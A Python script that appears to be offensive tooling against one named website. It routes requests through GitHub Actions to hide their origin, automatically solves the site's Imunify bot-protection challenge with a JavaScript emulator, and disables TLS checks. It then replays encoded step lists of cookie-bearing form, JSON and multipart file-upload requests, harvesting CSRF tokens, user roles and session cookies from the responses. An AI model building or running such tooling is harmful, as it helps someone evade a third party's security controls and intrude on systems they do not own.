#!/usr/bin/env python3
"""Relay steps runner via GitHub Actions egress untuk target Plesk/Imunify (reumatismo.org).

CMD = steps:<b64 json>  dengan json: {"cookies": {...}, "steps": [ {...}, ... ]}
step keys:
  m: GET|POST|PUT|DELETE (default GET)
  u: url (absolut atau path relatif BASE)
  d: dict form-urlencoded / atau string body
  j: objek JSON
  h: dict header tambahan
  save: nama file di out/ (body disimpan utuh)
  only: "status" (jangan print body)
  n: jumlah char preview (default 400)
Semua string di step mendukung template {{csrf}} (diisi dari csrfToken/csrf yang dipanen halaman sebelumnya).
"""
import os, sys, re, json, base64, subprocess, hashlib, io
import requests
import urllib3
urllib3.disable_warnings()

BASE = "https://www.reumatismo.org"
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) "
      "Chrome/131.0.0.0 Safari/537.36")
S = requests.Session()
S.headers.update({"User-Agent": UA, "Accept": "*/*", "Accept-Encoding": "identity"})
S.verify = False
VARS = {}
COUNT = 0


def save(name, b):
    os.makedirs("out", exist_ok=True)
    with open(os.path.join("out", name), "wb") as f:
        f.write(b)


def _solve(body_bytes):
    """Jalankan emulator wsidchk pada body challenge, kirim form/xhr, return True bila ada aksi."""
    js = os.path.join(os.path.dirname(os.path.abspath(__file__)), "wsidchk-emulate.js")
    try:
        p = subprocess.run(["node", js], input=body_bytes, stdout=subprocess.PIPE,
                           stderr=subprocess.PIPE, timeout=30)
        j = json.loads(p.stdout.decode("utf-8", "replace") or "{}")
    except Exception as e:
        print("CHAL_EMU_ERR", e, flush=True)
        return False
    acted = False
    for f in j.get("forms", []):
        act = (f.get("props") or {}).get("action") or ""
        qs = []
        for c in f.get("children", []):
            pr = c.get("props") or {}
            if pr.get("name"):
                qs.append(requests.utils.quote(str(pr.get("name"))) + "=" +
                          requests.utils.quote(str(pr.get("value", ""))))
        url = act if act.startswith("http") else BASE + act
        S.get(url + "?" + "&".join(qs), headers={"Referer": BASE + "/"}, timeout=40)
        acted = True
        print("CHAL_FORM", url.split("?")[0][-40:], flush=True)
    for x in j.get("xhr", []):
        u = x.get("url") or ""
        url = u if u.startswith("http") else BASE + u
        S.get(url, headers={"Referer": BASE + "/"}, timeout=40)
        acted = True
        print("CHAL_XHR", url[:80], flush=True)
    return acted


def rq(method, url, **kw):
    global COUNT
    if url.startswith("/"):
        url = BASE + url
    for attempt in range(5):
        try:
            r = S.request(method, url, timeout=60, **kw)
        except Exception as e:
            print("NETERR", type(e).__name__, str(e)[:200], flush=True)
            return None
        ct = (r.headers.get("Content-Type") or "")
        if r.content and (b"wsidchk" in r.content[:6000] or b"One moment, please" in r.content[:3000]):
            print("CHAL body len=%d attempt=%d" % (len(r.content), attempt), flush=True)
            if _solve(r.content):
                continue
            else:
                print("CHAL_NOSOLVE", r.content[:150], flush=True)
                return r
        return r
    return None


def harvest(r):
    txt = r.text if r is not None else ""
    for pat in [r'name="csrfToken"\s+value="([^"]{8,})"',
                r'name="csrf"\s+value="([^"]{8,})"',
                r'"csrfToken"\s*:\s*"([^"]{8,})"']:
        m = re.search(pat, txt)
        if m:
            VARS["csrf"] = m.group(1)
    m = re.search(r"<title>\s*([^<]{0,120})", txt)
    if m:
        VARS["title"] = " ".join(m.group(1).split())
    for pat in [r'"roles"\s*:\s*\[([^\]]*)\]']:
        m = re.search(pat, txt)
        if m:
            VARS["roles"] = m.group(1)


def summarize(r, step, idx):
    if r is None:
        print("STEP%d NETFAIL" % idx, flush=True)
        return
    loc = r.headers.get("Location") or ""
    ct = r.headers.get("Content-Type") or ""
    print("STEP%d %s %s -> %s len=%d ct=%s loc=%s title=%s" % (
        idx, step.get("m", "GET"), (BASE + step["u"])[:110] if step["u"].startswith("/") else step["u"][:110],
        r.status_code, len(r.content), ct.split(";")[0], loc[:110], VARS.get("title", "")[:70]), flush=True)
    txt = r.text
    errs = re.findall(r'<li>\s*<a href="#[^"]*"[^>]*>(.*?)</a>', txt)
    errs = [re.sub(r"<[^>]+>", "", e).strip() for e in errs[:8]]
    if errs:
        print("  ERRS:", " | ".join(e[:140] for e in errs), flush=True)
    for m in re.findall(r'class="alert[^"]*"[^>]*>(.{0,300}?)</div>', txt, re.S)[:3]:
        print("  ALERT:", " ".join(re.sub(r"<[^>]+>", " ", m).split())[:240], flush=True)
    if step.get("only") != "status":
        n = step.get("n", 400)
        body = txt[:n].replace("\n", " ")
        print("  BODY:", body[:n], flush=True)
    if r.headers.get("Set-Cookie"):
        print("  SETCOOKIE:", r.headers.get("Set-Cookie")[:200], flush=True)


def do_steps(payload):
    cookies = payload.get("cookies") or {}
    for k, v in cookies.items():
        S.cookies.set(k, v)
    for idx, step in enumerate(payload.get("steps", [])):
        # template substitution
        raw = json.dumps(step)
        for k, v in VARS.items():
            raw = raw.replace("{{%s}}" % k, json.dumps(v)[1:-1])
        step = json.loads(raw)
        kw = {}
        if step.get("h"):
            kw["headers"] = step["h"]
        if step.get("d") is not None:
            if isinstance(step["d"], str):
                kw["data"] = step["d"]
            else:
                kw["data"] = step["d"]
        if step.get("j") is not None:
            kw["json"] = step["j"]
            kw.setdefault("headers", {})
            kw["headers"].setdefault("Accept", "application/json")
        if step.get("f"):
            # multipart: f = {"file": ["name", "b64content", "mime"]}, dform = {...}
            files = {}
            for field, spec in step["f"].items():
                files[field] = (spec[0], base64.b64decode(spec[1]), spec[2])
            kw["files"] = files
        m = step.get("m", "GET")
        r = rq(m, step["u"], **kw)
        harvest(r)
        if r is not None and step.get("save"):
            save(step["save"], r.content)
        summarize(r, step, idx)
    cs = "; ".join("%s=%s" % (c.name, c.value) for c in S.cookies)
    print("COOKIES:", cs[:600], flush=True)
    print("VARS:", json.dumps({k: str(v)[:120] for k, v in VARS.items()}), flush=True)


def main():
    cmd = os.environ.get("CMD") or (sys.argv[1] if len(sys.argv) > 1 else "help")
    if cmd.startswith("steps:"):
        payload = json.loads(base64.b64decode(cmd[6:]).decode("utf-8"))
        do_steps(payload)
    elif cmd.startswith("get:"):
        r = rq("GET", cmd[4:])
        harvest(r)
        summarize(r, {"u": cmd[4:], "n": 600}, 0)
        cs = "; ".join("%s=%s" % (c.name, c.value) for c in S.cookies)
        print("COOKIES:", cs[:400], flush=True)
    else:
        print("usage: steps:<b64json> | get:<url>")


if __name__ == "__main__":
    main()
